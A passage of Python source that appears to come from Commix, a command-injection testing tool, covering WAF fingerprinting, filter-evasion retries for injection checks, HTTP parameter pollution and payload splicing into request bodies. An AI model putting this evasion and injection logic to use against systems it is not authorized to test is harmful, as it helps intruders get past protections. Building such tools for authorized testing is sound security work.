#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2027 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

import io
import re
import codecs
import difflib
import os
import sys
import json
import time
import shlex
import socket
import random
import string
import threading
import base64
import binascii
import importlib
import gzip
import zlib
import subprocess
import contextlib
import statistics
import tempfile
from glob import glob
from src.utils import common
from src.utils import logs
from src.utils import version
from src.utils import crypt_algos
from src.utils import jwt_audit
from src.core.parse import cmdline as menu
from src.utils import settings
from src.thirdparty.odict import OrderedDict
from src.core.requests import headers
from src.core.requests import requests
from src.core.requests import parameters
from src.core.requests import stability
from src.thirdparty.six.moves import urllib as _urllib
from src.thirdparty.six.moves import http_client as _http_client
from src.thirdparty.six.moves import html_parser as _html_parser
from src.thirdparty.colorama import Style, Fore
from src.thirdparty.flatten_json.flatten_json import flatten

try:
  if settings.PLATFORM == "mac":
    import readline
    if getattr(readline, '__doc__', '') is not None and 'libedit' in getattr(readline, '__doc__', ''):
      import gnureadline as readline
  else:
    import readline
except ImportError:
  try:
    import pyreadline as readline
  except ImportError:
    # Bound all the same: what reaches for it later then fails as a missing attribute, which the
    # callers already catch, rather than as a name that was never defined at all.
    readline = None
    settings.READLINE_ERROR = True

"""
Exiting, with the code the run ended on - which is how a caller tells an error from a finished run.
"""
def exit(code=0):
  # Said before the line that closes the run, so it is the last thing about the run itself.
  version.announce_if_outdated()
  if settings.VERBOSITY_LEVEL != 0:
    settings.print_data_to_stdout(settings.execution("Ending"))
  # Nothing runs after the line below, so the report is settled before it.
  logs.finalize_report(code if isinstance(code, int) else 0)
  os._exit(code if isinstance(code, int) else 0)

"""
Persist a new WAF/IPS finding when possible; defer the import to avoid a circular dependency.
"""
def persist_waf_finding():
  if menu.options.ignore_session or not settings.TARGET_NETLOC:
    return
  from src.utils import session_handler
  session_handler.import_waf_status(settings.TARGET_NETLOC, True)

"""
Matches a blocked response's headers and body against known WAF/CDN product signatures, so the
target can be named rather than spoken of in general terms. Tried once, the first time a block is
seen - 'detect_waf' only reaches here before 'settings.WAF_ENABLED' is set.
"""
def identify_waf(err):
  try:
    blob = str(getattr(err, "headers", "")) + str(err.read())
  except Exception:
    return None
  return identify_waf_in_text(blob)

"""
Matches text (a response body, or a blocked response's headers-and-body) against known WAF/CDN
product signatures, from 'settings.WAF_SIGNATURES'.
"""
def identify_waf_in_text(text):
  for name, regex in settings.WAF_SIGNATURES.items():
    if re.search(regex, text or ""):
      return name
  return None

"""
Flags the target as WAF/IPS-protected on a block-like HTTP status code.
"""
def detect_waf(err):
  err_code = getattr(err, "code", None)
  if str(err_code) in settings.WAF_BLOCK_HTTP_CODES and \
     not menu.options.skip_waf and \
     not settings.HOST_INJECTION:
    # A page met while links are collected, or what an ordinary request is answered with too, says nothing about a protection.
    if settings.CRAWLING_PHASE or err_code == settings.ORDINARY_ERROR_CODE:
      return False
    if not settings.WAF_ENABLED:
      settings.WAF_IDENTIFIED = identify_waf(err)
      if settings.WAF_IDENTIFIED:
        warn_msg = "'" + settings.WAF_IDENTIFIED + "' is protecting the target."
      else:
        warn_msg = "It seems some kind of WAF/IPS is protecting the target."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      settings.WAF_ENABLED = True
      persist_waf_finding()
    else:
      # Already evading and still blocked, so what is in use is not enough.
      escalate_waf_evasion()
    return True
  return False

"""
Whether what came back is the protection's own page rather than the application's.

The probe above carries an obvious attack, so a target that filters at all answers it with
something other than its own page. Where that answer is a status code, 'detect_waf' already has
it; where the filter answers in-band - its own short refusal, served as a 200, with the
application below never reached - nothing reading the code alone sees anything wrong, and the run
goes on sending payloads that were refused before the sink was reached.

Read as a ratio against what an ordinary request was answered with, rather than as a pattern:
what a refusal says is written by whoever wrote the filter, and the one thing every one of them
has in common is that it is not the page that was there before.
"""
def detect_waf_in_page(response):
  if settings.WAF_ENABLED or menu.options.skip_waf or settings.HOST_INJECTION:
    return False
  if response is None or isinstance(response, bool) or not settings.WAF_CHECK_BASELINE:
    return False
  from src.core.requests import requests
  requests.capture_original_page(response)
  page = settings.ORIGINAL_PAGE
  if not page or page == settings.WAF_CHECK_BASELINE:
    return False
  if page_ratio(settings.WAF_CHECK_BASELINE, page) >= settings.WAF_CHECK_RATIO:
    return False
  settings.WAF_IDENTIFIED = identify_waf_in_text(page)
  if settings.WAF_IDENTIFIED:
    warn_msg = "'" + settings.WAF_IDENTIFIED + "' is protecting the target."
  else:
    warn_msg = "It seems some kind of WAF/IPS is protecting the target, answering in-band."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  settings.WAF_ENABLED = True
  persist_waf_finding()
  return True

"""
Whether the probe's refusal, served with an error status that is not a block, is the protection's page.

Read only once the ordinary request has answered, and against the page that request was answered
with: a refusal that does not read like that page is not the target's own, whatever its status.
"""
def detect_waf_in_refusal(err):
  if settings.WAF_ENABLED or menu.options.skip_waf or settings.HOST_INJECTION or not settings.WAF_CHECK_BASELINE:
    return False
  code = str(getattr(err, "code", ""))
  page = getattr(err, "page_text", None)
  if not code.isdigit() or int(code) < 400 or code in settings.WAF_BLOCK_HTTP_CODES or page is None:
    return False
  if page == settings.WAF_CHECK_BASELINE or page_ratio(settings.WAF_CHECK_BASELINE, page) >= settings.WAF_CHECK_RATIO:
    return False
  settings.WAF_IDENTIFIED = identify_waf_in_text(page)
  if settings.WAF_IDENTIFIED:
    warn_msg = "'" + settings.WAF_IDENTIFIED + "' is protecting the target."
  else:
    warn_msg = "It seems some kind of WAF/IPS is protecting the target, refusing the probe with HTTP '" + code + "'."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  settings.WAF_ENABLED = True
  persist_waf_finding()
  return True

"""
Detection of WAF/IPS protection.
"""
def check_waf(url, http_request_method):
  payload = _urllib.parse.quote(settings.WAF_CHECK_PAYLOAD)
  info_msg = "Checking whether some kind of WAF/IPS is protecting the target."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  if settings.VERBOSITY_LEVEL >= 1:
    # Shown the way it was written, as every other payload is - what goes on the wire is encoded,
    # and that is what the traffic at '-v 2' shows.
    settings.print_data_to_stdout(settings.print_payload(settings.WAF_CHECK_PAYLOAD))
  payload = "".join(random.sample(string.ascii_uppercase, k=4)) + "=" + payload
  if not "?" in url:
    payload = "?" + payload
  else:
    payload = settings.POST_DATA_PARAM_DELIMITER + payload
  url = url + payload
  if settings.USER_DEFINED_POST_DATA:
    request = _urllib.request.Request(remove_tags(url), remove_tags(settings.USER_DEFINED_POST_DATA).encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER), method=http_request_method)
  else:
    request = _urllib.request.Request(remove_tags(url), method=http_request_method)
  # Sent with the headers the run was given, a marked one with its marker taken out: the probe is read against the page an ordinary request got, and one that left them out is no longer that request.
  marked = (settings.USER_AGENT_INJECTION, settings.REFERER_INJECTION, settings.HOST_INJECTION)
  settings.USER_AGENT_INJECTION = settings.REFERER_INJECTION = settings.HOST_INJECTION = None
  try:
    headers.do_check(request)
  finally:
    settings.USER_AGENT_INJECTION, settings.REFERER_INJECTION, settings.HOST_INJECTION = marked
  return request, url

"""
Check injection technique(s) status.
"""
def injection_techniques_status():
  if settings.RESULTS_BASED_STATE is not True and \
     settings.EVAL_BASED_STATE is not True and \
     settings.BOOLEAN_BASED_STATE is not True and \
     settings.TIME_BASED_STATE is not True and \
     settings.FILE_BASED_STATE is not True and \
     settings.TEMPFILE_BASED_STATE is not True and \
     settings.OOB_STATE is not True :
    return False
  else:
    return True

# The state flag each technique's confirmation set - needed to roll one back if the final check below finds it was a false positive.
_STATE_BY_TECHNIQUE = {
  settings.INJECTION_TECHNIQUE.RESULTS_BASED: "RESULTS_BASED_STATE",
  settings.INJECTION_TECHNIQUE.DYNAMIC_CODE: "EVAL_BASED_STATE",
  settings.INJECTION_TECHNIQUE.BOOLEAN_BASED: "BOOLEAN_BASED_STATE",
  settings.INJECTION_TECHNIQUE.TIME_BASED: "TIME_BASED_STATE",
  settings.INJECTION_TECHNIQUE.FILE_BASED: "FILE_BASED_STATE",
  settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED: "TEMPFILE_BASED_STATE",
  settings.INJECTION_TECHNIQUE.OOB: "OOB_STATE",
}

"""
The techniques whose confirmation is read off the target rather than carried by the payload.

A response time that is longer than it was before is evidence about the target's own behaviour -
which a loaded network or a coincidence can imitate, so it is worth asking a second time before it
is believed.

The rest prove themselves by what came back, or are asked again by the technique itself: a page
oracle is confirmed both ways round and once more before it is reported, so a different oracle
cannot add to it - and a target that cannot hold a delay (a gateway cut-off, a short execution
limit, a filter on the delay command) would take a finding back that was never wrong. A six-character
tag this run invented, written to a file and fetched out of the web root, or a hostname only this
run knows being resolved, is not something a target produces without having run the command. The
litmus is built on 'test', '$?' and '$((...))' as well, which a filter on '-' or '$' blocks outright.
"""
_INFERRED_TECHNIQUES = (
  settings.INJECTION_TECHNIQUE.TIME_BASED,
  settings.INJECTION_TECHNIQUE.BOOLEAN_BASED,
)

"""
A boolean finding asked again with questions the run has not used before, the way the reference
re-asks a finding that rests only on an inference: a page that refuses at random, taught to the
oracle as one of the two answers, agrees with a few of them by chance and not with all. True only
where every pair comes back the way it was asked; a payload that cannot be written takes nothing back.
"""
def _boolean_reasked(url, http_request_method, boundary, vuln_parameter):
  from src.core.techniques.boolean_based import bb_injector
  prefix, suffix, separator, whitespace = boundary
  restore_oracle((url, vuln_parameter, settings.INJECTION_TECHNIQUE.BOOLEAN_BASED, separator))
  payloads = boolean_based_payloads()
  for _ in range(settings.BOOLEAN_RECHECK_PAIRS):
    tag = "".join(random.choice(string.ascii_uppercase) for _ in range(7))
    for holds in (True, False):
      payload = payloads.decision(separator, tag, len(tag), holds=holds)
      if not payload:
        return True
      answer, _ = bb_injector.answer(payload, prefix, suffix, whitespace, http_request_method, url, vuln_parameter)
      if answer is not holds:
        return False
  return True

"""
One last check of the parameter as a whole, once every applicable technique has already had its own
turn - a result-based or dynamic-code finding is an echoed value and is left as it stands, but a
parameter that only ever rests on an inference (boolean/time/file/tempfile/out-of-band) is asked the
same question once more before it is reported, the way the earlier per-technique confirmations were
each asked it on their own. 'mark' is the length of settings.CONFIRMED_INJECTION_POINTS before this
parameter's techniques ran, so only the entries they just added are the ones being re-asked about.
"""
def final_false_positive_check(url, http_request_method, check_parameter, timesec, mark, pending=None):
  new_points, file_rows = findings_to_reask(url, mark)
  if not new_points:
    return
  from src.core.techniques.tempfile_based import tfb_handler
  boolean_rows = [row for row in new_points if row[0] == settings.INJECTION_TECHNIQUE.BOOLEAN_BASED]
  time_rows = [row for row in new_points if row[0] == settings.INJECTION_TECHNIQUE.TIME_BASED]
  boundary = settings.CONFIRMED_BOUNDARY.get(settings.CHECKING_PARAMETER)
  prefix, suffix, separator, whitespace = boundary
  from src.core.controller import injector
  # One line for the whole parameter, said once - not the per-technique wording each technique's
  # own confirmation already prints on the way here.
  info_msg = "Checking if the injection point on " + settings.CHECKING_PARAMETER + " is a false positive"
  if settings.VERBOSITY_LEVEL != 0:
    info_msg = info_msg + "." + settings.END_LINE.LF
  else:
    info_msg = info_msg + ", please wait..."
  settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_info_msg(info_msg))
  # The boolean finding re-asked first: standing, it stands for the parameter, as one technique that
  # proved itself always has; taken back, a time-based finding of the same pass is asked its own way.
  output = _boolean_reasked(url, http_request_method, boundary, boolean_rows[0][2]) if boolean_rows else None
  # A boolean finding taken back is the target answering inconsistently: what is read through any other is confirmed byte by byte.
  if boolean_rows and output is False:
    settings.BOOLEAN_JITTER_SEEN = True
  # A created file read back through the page is asked again through its own channel, as a boolean finding is.
  if not output and file_rows:
    output = tfb_handler.oracle_reasked(url, file_rows[0][2], separator, settings.BOOLEAN_RECHECK_PAIRS)
  if not output and time_rows:
    # Never below the minimum safe delay the technique itself used: a shorter one hides inside a slow target's own time.
    timesec = max(timesec or 0, min_safe_timesec())
    # The executor hands back elapsed time only while this flag is set - unset it hands back the raw
    # response instead, which is all the litmus this reuses was ever written to read.
    previous = settings.TIME_RELATED_ATTACK
    settings.TIME_RELATED_ATTACK = True
    try:
      # Silent: this prints its own single line above, not the per-request chatter the reused check
      # would otherwise add underneath it - but still asks for its dots, one per real request, same
      # as every other multi-request progress line here.
      _, output = injector.false_positive_check(separator, "", "", prefix, suffix, whitespace, timesec, http_request_method,
                                                 url, check_parameter, None, 1, False, 0, 0, False,
                                                 settings.INJECTION_TECHNIQUE.TIME_BASED, silent=True, show_dots=True)
      # This litmus leans on '$?' and '$((...))' to read its own exit status back, which a
      # technique other than time/boolean-based never needed and a filter on '$' blocks outright -
      # a confirmed file/tempfile/OOB finding would otherwise be taken back over a limitation in
      # the re-ask, not in the finding. Retried once, already-'$'-free, before giving up.
      if not output and not settings.SKIP_SUBST and separator in (";", "\n", "\r\n", "&", "|"):
        settings.SKIP_SUBST = True
        try:
          _, output = injector.false_positive_check(separator, "", "", prefix, suffix, whitespace, timesec, http_request_method,
                                                     url, check_parameter, None, 1, False, 0, 0, False,
                                                     settings.INJECTION_TECHNIQUE.TIME_BASED, silent=True, show_dots=True)
          # Still nothing, and the confirmed boundary's own whitespace is a literal space - the one
          # character the '$'-free retry above never swapped out. A horizontal tab reaches the same
          # 'if test ... then sleep ... fi', is just as much a POSIX word separator, and is not what
          # a filter written against a literal space character, specifically, is looking for.
          if not output and whitespace == settings.SINGLE_WHITESPACE:
            _, output = injector.false_positive_check(separator, "", "", prefix, suffix, "\t", timesec, http_request_method,
                                                       url, check_parameter, None, 1, False, 0, 0, False,
                                                       settings.INJECTION_TECHNIQUE.TIME_BASED, silent=True, show_dots=True)
        finally:
          settings.SKIP_SUBST = False
      # None of the above helps a filter built around a literal '-' rather than whitespace or '$' -
      # every numeric 'test' this litmus writes leans on '-eq', whichever of the branches above built
      # it. 'dashlesstest' already reads that the dash-free way ('=' in its place), so one more try
      # with it applied is the same finding, asked a way this one filter does not catch.
      if not output and "dashlesstest" not in settings.MULTI_ENCODED_PAYLOAD and \
         not (settings.USER_APPLIED_TAMPER or menu.options.tamper):
        settings.AUTO_TAMPER.append("dashlesstest")
        tamper_scripts(stored_tamper_scripts=True)
        _, output = injector.false_positive_check(separator, "", "", prefix, suffix, whitespace, timesec, http_request_method,
                                                   url, check_parameter, None, 1, False, 0, 0, False,
                                                   settings.INJECTION_TECHNIQUE.TIME_BASED, silent=True, show_dots=True)
    finally:
      settings.TIME_RELATED_ATTACK = previous
  if settings.VERBOSITY_LEVEL == 0:
    settings.print_data_to_stdout(" (done)")
  if not output:
    # Said out loud, because what was already announced as found is being taken back here - left
    # silent, the line that follows reads as though the technique above had never confirmed at all.
    warn_msg = (settings.CHECKING_PARAMETER + " did not answer the same boundary a second time, so the "
                "finding" + ('s', '')[len(new_points) == 1] + " reported above " +
                ("is", "are")[len(new_points) != 1] + " discarded as a false positive.")
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    settings.CONFIRMED_INJECTION_POINTS = settings.CONFIRMED_INJECTION_POINTS[:mark]
    settings.IDENTIFIED_COMMAND_INJECTION = False
    for row in new_points:
      setattr(settings, _STATE_BY_TECHNIQUE[row[0]], False)
    # What the discarded findings registered goes with them, or they would still be exploited and proved.
    if pending is not None:
      del settings.PENDING_POST_DETECTION_ACTIONS[pending[0]:]
      del settings.PROOF_EXECUTORS[pending[1]:]
      settings.PENDING_OS_SHELL_ENTRY = pending[2]
    if not settings.CONFIRMED_INJECTION_POINTS:
      settings.INJECTION_CHECKER = False
      settings.UNCONFIRMED_FILE_REMOVER = None
    # And out of the session, where each was written the moment it was found - or the next run resumes it.
    from src.utils import session_handler
    session_handler.discard_injection_points(url, http_request_method, new_points)

"""
What a pass found that rests on an inference alone, which the re-ask above has not yet confirmed.
"""
def unverified_findings(url, mark):
  return findings_to_reask(url, mark)[0]

# What of a pass its closing re-ask asks again (with the created files read back through a page among them), or nothing where it asks none.
def findings_to_reask(url, mark):
  new_points = settings.CONFIRMED_INJECTION_POINTS[mark:]
  if not new_points or settings.LOAD_SESSION:
    return [], []
  boundary = settings.CONFIRMED_BOUNDARY.get(settings.CHECKING_PARAMETER)
  # A created file read back through the page is a page oracle's answer, not the tag itself coming back.
  from src.core.techniques.tempfile_based import tfb_handler
  file_rows = [row for row in new_points if boundary and row[0] == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED and tfb_handler.oracle_active(url, row[2], boundary[2])]
  # One technique that proved itself is enough for the parameter, so there is nothing here to take
  # back - whatever the inference-based ones alongside it would have answered on a second ask.
  if any(row[0] not in _INFERRED_TECHNIQUES and row not in file_rows for row in new_points):
    return [], []
  # A boolean finding read through an oracle the user named is read as named, and stands as before.
  if any(row[0] == settings.INJECTION_TECHNIQUE.BOOLEAN_BASED for row in new_points) and boolean_oracle_given():
    return [], []
  if not boundary:
    return [], []
  return new_points, file_rows

# One pass of the techniques and its re-ask: left any other way (moved on, quit at a prompt, the connection lost), what it inferred is not kept.
def run_unverified_pass(unverified, action):
  settings.UNVERIFIED_PASS = unverified
  try:
    return action()
  except BaseException:
    forget_unverified_findings(*unverified)
    raise
  finally:
    settings.UNVERIFIED_PASS = None

# A pass left before its re-ask takes those findings out of the session, as only one that passed it is kept - its own rows, not those written before it.
def forget_unverified_findings(url, http_request_method, mark, after_row=None):
  points = unverified_findings(url, mark)
  if points:
    from src.utils import session_handler
    session_handler.discard_injection_points(url, http_request_method, points, after_row)

"""
A boundary only findings the re-ask just took back had confirmed is not the parameter's: the passes
after this one are not narrowed to it. What was confirmed before the pass ('pinned', None for
nothing) is put back; 'found' is how many points there were before the re-ask.
"""
def put_back_boundary_of_discarded(pinned, found):
  if len(settings.CONFIRMED_INJECTION_POINTS) >= found:
    return
  if pinned is None:
    settings.CONFIRMED_BOUNDARY.pop(settings.CHECKING_PARAMETER, None)
  else:
    settings.CONFIRMED_BOUNDARY[settings.CHECKING_PARAMETER] = pinned

"""
Check for quoted values
"""
def quoted_value(value):
  return '"' + value + '"'

"""
Payload fixation
"""
def payload_fixation(payload):

  payload = _urllib.parse.unquote(payload)
  payload = _urllib.parse.quote(payload, errors=settings.RAW_BYTE_HANDLER)
  return payload

"""
Get response output
"""
def get_response(output):
  request = _urllib.request.Request(output)
  headers.do_check(request)
  response = headers.check_http_traffic(request)
  if response is None:
    response = headers.resend(request)
  return response

"""
Check for non custom parameters.
"""
def process_non_custom():
  if settings.CUSTOM_INJECTION_MARKER and not settings.SKIP_NON_CUSTOM_PARAMS:
    while True:
      message = "Other non-custom parameters found."
      message += " Do you want to process them too? [Y/n] "
      process = common.read_input(message, default="Y", check_batch=True)
      if process in settings.CHOICE_YES:
        settings.CUSTOM_INJECTION_MARKER = False
        settings.SKIP_NON_CUSTOM_PARAMS = settings.IGNORE_USER_DEFINED_POST_DATA = False
        # The marked places were listed only for their own pass; the other parameters are limited by '-p' alone.
        settings.TESTABLE_PARAMETERS_LIST = parse_parameter_list(menu.options.test_parameter) if menu.options.test_parameter else []
        return 
      elif process in settings.CHOICE_NO:
        settings.SKIP_NON_CUSTOM_PARAMS = True
        settings.IGNORE_USER_DEFINED_POST_DATA = False
        return 
      elif process in settings.CHOICE_QUIT:
        raise SystemExit()
      else:
        common.invalid_option(process)
        pass

"""
Process the defined injectable value
"""
"""
The same parameter sent twice, with the payload where the application will read it.

A filter and the application behind it do not have to agree about which of two same-named parameters
counts. Where they disagree, a value that passes inspection can be sent in the occurrence the filter
reads, and the payload in the one the application reads.

Which that is belongs to the platform, so the banner decides it. A platform that joins the two rather
than choosing between them is told about instead of worked around: a joined value arrives with the
separator inside it, and there is no comment in a shell that can swallow one the way there is in a
query, so nothing sent this way would run.
"""
def polluted_parameter(target, payload):
  if not menu.options.hpp or not payload:
    return target
  if settings.IS_JSON or settings.IS_XML or settings.IS_GRAPHQL or settings.IS_MULTIPART:
    if not settings.HPP_POSITION_SAID:
      settings.HPP_POSITION_SAID = True
      warn_msg = "Parameter pollution applies to ordinary GET and POST parameters, not to a structured body."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return target
  # The parameter the payload landed in, named by what sits in front of it.
  at = target.rfind(payload)
  if at < 1:
    return target
  named = re.search(r"([^&?=\s]+)=$", target[:at])
  if not named:
    return target
  banner = (settings.SERVER_BANNER or "").lower()
  if any(_ in banner for _ in settings.HPP_CONCATENATES):
    if not settings.HPP_POSITION_SAID:
      settings.HPP_POSITION_SAID = True
      warn_msg = "This target joins same-named parameters rather than choosing between them, which leaves "
      warn_msg += "the separator inside the command - '--hpp' cannot help here."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return target
  first_wins = any(_ in banner for _ in settings.HPP_FIRST_WINS)
  last_wins = any(_ in banner for _ in settings.HPP_LAST_WINS)
  name = named.group(1)
  # The parameter's own value, not the stand-in that replaces it where the sink turned out not to
  # need it: this occurrence is the one meant to read as the value the application was sent, and a
  # filter that checks the shape of what it is given rejects three random letters where it would
  # have passed an address. The payload's own occurrence still carries whatever is in the carrier.
  original = settings.VALUE_SKIPPED_EARLY[0] if settings.VALUE_SKIPPED_EARLY else settings.TESTABLE_VALUE
  original = original if original and original.strip() else ""
  if not settings.HPP_POSITION_SAID:
    settings.HPP_POSITION_SAID = True
    info_msg = "Sending '" + name + "' twice, with the payload "
    info_msg += "first" if first_wins else "last"
    # Which occurrence is read was established only where the banner named a platform that is known
    # to choose one. A banner that named nothing, or nothing recognised, leaves the position where
    # the most commonly tested platforms read it - which is a guess, and is said as one rather than
    # as something the target was asked.
    if first_wins or last_wins:
      info_msg += " - which is the one '" + settings.SERVER_BANNER + "' reads."
    elif settings.SERVER_BANNER:
      info_msg += ", which is where the platforms most often tested read it - '" + settings.SERVER_BANNER
      info_msg += "' names nothing that says which of the two it chooses."
    else:
      info_msg += ", which is where the platforms most often tested read it - this target named "
      info_msg += "nothing to decide it by."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  if first_wins:
    polluted = payload + "&" + name + "=" + original
  else:
    polluted = original + "&" + name + "=" + payload
  return target[:at] + polluted + target[at + len(payload):]

"""
Splice the payload into what carries it.

'pollute' is the caller's to say, because only the caller knows what it is handing over. A query
string and a form body separate their parameters with '&' and can carry the same name twice; a
cookie separates with ';', and a second '&name=' there is not another cookie but more of the value
of the first - so a carrier that was not asked to be polluted is left as it is.
"""
def process_injectable_value(payload, data, pollute=False):
  # An empty value has nothing to mask, and masking on one would put the tag between every
  # character of the carrier - the injection tag already says where the payload goes, so an empty
  # value is spliced on that alone. Stood in for by a single whitespace, as it was, that space
  # reached the target as the value's own first byte, in front of every payload: a sink reading
  # that byte for itself - a leading '|' handed to an interpreter's own open() - was never once
  # sent the separator it was being tested with.
  if len(settings.TESTABLE_VALUE) == 0:
    spliced = data.replace(settings.INJECT_TAG, payload)
    return polluted_parameter(spliced, payload) if pollute else spliced
  # Regenerate the tag if it overlaps the testable value.
  random_tag = settings.RANDOM_TAG
  while random_tag in settings.TESTABLE_VALUE or settings.TESTABLE_VALUE in random_tag:
    random_tag = ''.join(random.choice(string.ascii_uppercase + string.digits + string.ascii_lowercase) for _ in range(10))
  # Masked everywhere but inside the injection tag, which a one-letter value such as 'N' is part of.
  masked = settings.INJECT_TAG.join(_.replace(settings.TESTABLE_VALUE, random_tag) for _ in data.split(settings.INJECT_TAG))
  if settings.TESTABLE_VALUE in masked.replace(settings.INJECT_TAG, ""):
    spliced = masked.replace(settings.INJECT_TAG, "").replace(settings.TESTABLE_VALUE, payload).replace(random_tag, settings.TESTABLE_VALUE)
  else:
    # The value goes with the tag on either side of it: a marker at its start leaves it behind the tag.
    spliced = masked.replace(random_tag + settings.INJECT_TAG, settings.INJECT_TAG).replace(settings.INJECT_TAG + random_tag, settings.INJECT_TAG).replace(settings.INJECT_TAG, payload).replace(random_tag, settings.TESTABLE_VALUE)
  return polluted_parameter(spliced, payload) if pollute else spliced

"""
A JSON, GraphQL or XML body with the payload in it, escaped for the string it is going into.
"""
def structured_body(payload, data):
  if settings.IS_JSON:
    # Escaped for the string it is going into, not decoded: a payload is not URL-encoded by the
    # time it gets here, so unquoting it only ever damaged one that held a per-cent sign.
    data = process_injectable_value(escape_json_value(payload), data)
    try:
      data = json_data(data)
    except ValueError:
      pass
    return data
  elif settings.IS_GRAPHQL:
    # A document is not URL-encoded either, and escapes for its own string syntax alone.
    return process_injectable_value(graphql_escape_payload(payload), data)
  # Likewise here: nothing to decode, and the characters XML cannot carry at all are dropped.
  return restore_xml_layout(process_injectable_value(xml_encode_payload(strip_xml_forbidden(payload)), data))

"""
Change a body everywhere but inside the files a multipart one uploads, which hold no marker of the user's.
"""
def outside_uploaded_files(data, change):
  boundary = multipart_boundary(data) if "filename" in data else ""
  if not boundary:
    return change(data)
  parts = re.split("((?:\\A|\r?\n)--" + re.escape(boundary) + ")", data)
  return "".join(_ if re.search(settings.UPLOADED_FILE_REGEX, _) else change(_) for _ in parts)

"""
Remove all injection tags from provided data
"""
def remove_tags(data):
  if not data:
    data = ""
  data = data.replace(settings.INJECT_TAG,"").replace(settings.ASTERISK_MARKER, "").replace(settings.RANDOM_TAG, "")
  # The marker character is one only where the run found it in the user's own input - anywhere else
  # it is an ordinary character, and a command such as "ls *.php" has to reach the target intact.
  if settings.CUSTOM_INJECTION_MARKER is not None:
    data = outside_uploaded_files(data, lambda text: text.replace(settings.CUSTOM_INJECTION_MARKER_CHAR, ""))
  return data

"""
Process data with custom injection marker character ('*')
"""
def process_custom_injection_data(data, header_list=False):
  if not isinstance(data, str):
    # Safely return empty string if input is not a valid string
    return ""

  if settings.CUSTOM_INJECTION_MARKER is not None:
    lines = []
    # Only a '--headers' list is lines joined by an escaped newline; elsewhere one is part of a value.
    for line in data.split(settings.END_LINE.ESCAPED_LF) if header_list else [data]:
      if not line.startswith(settings.ACCEPT) and settings.CUSTOM_INJECTION_MARKER_CHAR in line:
        if menu.options.test_parameter is not None and settings.CUSTOM_INJECTION_MARKER is False:
          line = remove_tags(line)
        # In a header, a media range or a quality value is not a marker.
        kept = settings.PROBLEMATIC_CUSTOM_INJECTION_PATTERNS + "|" if header_list else ""
        line = outside_uploaded_files(line, lambda text: re.sub(kept + re.escape(settings.CUSTOM_INJECTION_MARKER_CHAR), lambda match: settings.ASTERISK_MARKER if match.group(0) == settings.CUSTOM_INJECTION_MARKER_CHAR else match.group(0), text))
      lines.append(line)
    if not header_list:
      return lines[0]

    # Remove duplicates, then rejoin lines
    # Taken off as the sequence it is, not as the set of characters it is written with: rstrip()
    # reads its argument as a set, so a value ending in 'n' or a backslash lost them here.
    data = settings.END_LINE.ESCAPED_LF.join(list(dict.fromkeys(lines)))
    while data.endswith(settings.END_LINE.ESCAPED_LF):
      data = data[:-len(settings.END_LINE.ESCAPED_LF)]

  return data

"""
Check for custom injection marker character ('*').
"""
def custom_injection_marker_character(url, http_request_method):
  found = settings.CUSTOM_INJECTION_MARKER = False
  settings.CUSTOM_INJECTION_MARKER_PARAMETERS_LIST = []
  
  if url and settings.CUSTOM_INJECTION_MARKER_CHAR in url:
    option = "'-u'"
    found = settings.CUSTOM_INJECTION_MARKER = settings.INJECTION_MARKER_LOCATION.URL = True
  if menu.options.data and outside_uploaded_files(menu.options.data, lambda text: text.replace(settings.CUSTOM_INJECTION_MARKER_CHAR, "")) != menu.options.data:
    option = str(http_request_method) + " body"
    found = settings.CUSTOM_INJECTION_MARKER = settings.INJECTION_MARKER_LOCATION.DATA = True
  if not found:
    option = "option '--header(s)/--user-agent/--referer/--cookie'"
  # Whether the value carries the marker that says where a payload goes.
  def has_marker(value):
    return bool(value) and settings.CUSTOM_INJECTION_MARKER_CHAR in re.sub(settings.PROBLEMATIC_CUSTOM_INJECTION_PATTERNS, "", value)

  if has_marker(menu.options.cookie):
    settings.CUSTOM_INJECTION_MARKER = settings.COOKIE_INJECTION = settings.INJECTION_MARKER_LOCATION.COOKIE = True
  if has_marker(menu.options.agent):
    settings.CUSTOM_INJECTION_MARKER = settings.INJECTION_MARKER_LOCATION.HTTP_HEADERS = settings.USER_AGENT_INJECTION = True
  if has_marker(menu.options.referer):
    settings.CUSTOM_INJECTION_MARKER = settings.INJECTION_MARKER_LOCATION.HTTP_HEADERS = settings.REFERER_INJECTION = True
  if has_marker(menu.options.host):
    settings.CUSTOM_INJECTION_MARKER = settings.INJECTION_MARKER_LOCATION.HTTP_HEADERS = settings.HOST_INJECTION = True
  if has_marker(menu.options.header) or has_marker(menu.options.headers):
     settings.CUSTOM_INJECTION_MARKER = settings.INJECTION_MARKER_LOCATION.CUSTOM_HTTP_HEADERS = True
  if settings.CUSTOM_HEADER_CHECK and settings.CUSTOM_HEADER_CHECK != settings.ACCEPT:
    if not header_named(settings.CUSTOM_HEADER_CHECK, settings.TESTABLE_PARAMETERS_LIST):
      settings.CUSTOM_INJECTION_MARKER = True
    else:
      settings.CUSTOM_HEADER_INJECTION = True

  if settings.CUSTOM_INJECTION_MARKER:
    while True:
      message = "Custom injection marker ('" + settings.CUSTOM_INJECTION_MARKER_CHAR + "') found in " + option +". "
      message += "Do you want to process it? [Y/n] "
      procced_option = common.read_input(message, default="Y", check_batch=True)
      if procced_option in settings.CHOICE_YES:
        return True
      elif procced_option in settings.CHOICE_NO:
        return False
      elif procced_option in settings.CHOICE_QUIT:
        raise SystemExit()
      else:
        common.invalid_option(procced_option)
        pass

"""
Logging a debug message when a specific injection technique is being skipped.
"""
def skipping_technique(technique, injection_type, state):
  if settings.VERBOSITY_LEVEL != 0 and state is not True:
